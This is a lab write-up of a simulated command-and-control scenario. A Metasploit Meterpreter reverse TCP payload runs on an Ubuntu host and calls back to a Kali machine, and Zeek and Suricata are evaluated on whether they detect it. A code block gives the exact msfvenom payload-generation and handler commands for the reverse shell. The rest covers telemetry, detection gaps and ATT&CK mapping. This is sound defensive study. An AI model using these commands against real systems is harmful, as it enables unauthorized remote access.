# Scenario 06 — C2 Simulation with Metasploit

## Objective

Generate a custom Linux x64 Meterpreter reverse TCP payload with `msfvenom`, establish a command-and-control (C2) session from Ubuntu Desktop to Kali Linux, and evaluate Zeek (`conn.log`) and Suricata detection capabilities.

## Environment

| Role | Hostname / Label | IP Address | Relevant Services / Tools |
|---|---|---|---|
| Attacker / C2 | `kali` | `10.0.2.4` | `msfvenom`, `msfconsole` (`exploit/multi/handler` on `4444/tcp`) |
| Target | `Ubuntu-Desktop` | `10.0.2.15` | `shell.elf` (`pid=167194`), `ss` |
| Monitoring | `Ubuntu-Server` | `10.0.2.3` | Zeek (`conn.log`), Suricata (`eve.json`) |

## Observed Activity

1. **Payload generation & handler:** Generated `shell.elf` (`1138480 bytes`) using `linux/x64/meterpreter_reverse_tcp` (`LHOST=10.0.2.4`, `LPORT=4444`) and started `exploit/multi/handler`.
2. **Session establishment:** Executed `shell.elf` on `Ubuntu-Desktop`, opening Meterpreter session 1 (`10.0.2.4:4444 -> 10.0.2.15:57026`) and confirming `sysinfo` (`Ubuntu 26.04`) and `getuid` (`kv4lix`).
3. **Host socket verification:** `sudo ss -tnp | grep 4444` confirmed the active `ESTAB` TCP connection owned by `shell.elf`.

```bash
# Kali — generate stageless ELF payload and start handler
msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=10.0.2.4 LPORT=4444 -f elf -o shell.elf
msfconsole -q -x "use exploit/multi/handler; set payload linux/x64/meterpreter_reverse_tcp; set LHOST 10.0.2.4; set LPORT 4444; run"

# Ubuntu Desktop — verify active C2 socket
sudo ss -tnp | grep 4444

# Ubuntu Server — Zeek conn.log and Suricata check
sudo grep '4444' /opt/zeek/logs/current/conn.log
sudo grep -a '"event_type":"alert"' /var/log/suricata/eve.json | grep "4444"
```

## Available Telemetry

- **Host (`ss -tnp`):** Confirmed `ESTAB` socket `10.0.2.15:57026 -> 10.0.2.4:4444` bound to `users:(("shell.elf",pid=167194,fd=4))`.
- **Zeek (`/opt/zeek/logs/current/conn.log`):** Recorded a long-duration, low-volume TCP session (`conn_state: "SF"`, `history: "DdAfFr"`) lasting `139.7259...` seconds with `orig_bytes: 496` and `resp_bytes: 432` (`orig_pkts: 9`, `resp_pkts: 6`).
- **Suricata (`/var/log/suricata/eve.json`):** `grep "4444"` returned zero alerts.

## Confirmed Detections

- **None (automated alerting):** Suricata triggered zero alerts on port `4444`, and Zeek `conn.log` required manual hunting/inspection after session closure or log flush.

## Investigation Findings

Although Suricata did not alert on the custom `msfvenom` payload over port `4444`, Zeek `conn.log` telemetry exposed the behavioral anomaly: a long-lived session (`~139.7s`) with minimal data exchange (`496`/`432` bytes), which is a primary hunting indicator for C2 beaconing and idle reverse shells.

## Detection Gaps

- **Confirmed Suricata Gap:** Custom unsigned ELF payload over a non-standard TCP port (`4444`) did not match default ET signatures.
- **Zeek Flush Latency:** Zeek only writes complete `conn.log` records upon connection closure or log rotation/restart, introducing detection latency for active long-lived C2 channels.
- Host-based Wazuh alerts for `shell.elf` execution were not evaluated in this scenario's evidence set.

## Background Noise

- None observed in the `4444` queries for `conn.log` or `eve.json`.

## MITRE ATT&CK Mapping

- [T1071 — Application Layer Protocol](https://attack.mitre.org/techniques/T1071/) (Observed: Meterpreter reverse TCP on `4444/tcp`; Supporting Telemetry: Zeek `conn.log` and `ss -tnp`; Gap: Suricata).
- [T1105 — Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) (Observed: staging/execution of `shell.elf`; Supporting Telemetry: `ss -tnp` process binding).

## Evidence References

1. [Metasploit payload & handler](../../evidence/screenshots/06-c2-simulation_01-attack-kali-msfconsole-handler.png) — `msfvenom` generation and `multi/handler` listening on `10.0.2.4:4444`.
2. [Meterpreter session opened](../../evidence/screenshots/06-c2-simulation_02-attack-meterpreter-session-opened.png) — Session 1 established from `10.0.2.15:57026`.
3. [Meterpreter `sysinfo` and `getuid`](../../evidence/screenshots/06-c2-simulation_03-attack-meterpreter-sysinfo.png) — Confirms `Ubuntu-Desktop` and `kv4lix`.
4. [Active socket on target](../../evidence/screenshots/06-c2-simulation_04-connection-active-ss-desktop.png) — `ss -tnp` showing `shell.elf` (`pid=167194`).
5. [Zeek `conn.log` C2 pattern](../../evidence/screenshots/06-c2-simulation_05-detection-zeek-c2-connlog.png) — `139.7s` duration with `496`/`432` bytes.
6. [Suricata C2 signature gap](../../evidence/screenshots/06-c2-simulation_06-suricata-no-c2-signature-gap.png) — Zero alerts matching `4444`.

## Lessons Learned

- Long-duration, low-byte-count `conn.log` entries (`duration` vs `orig_bytes`/`resp_bytes`) are effective network-hunting indicators when signature-based IDS misses custom C2 payloads.
- Operationalizing Zeek for live C2 detection requires periodic log rotation or active-connection monitoring scripts rather than relying solely on closed-session `conn.log` entries.
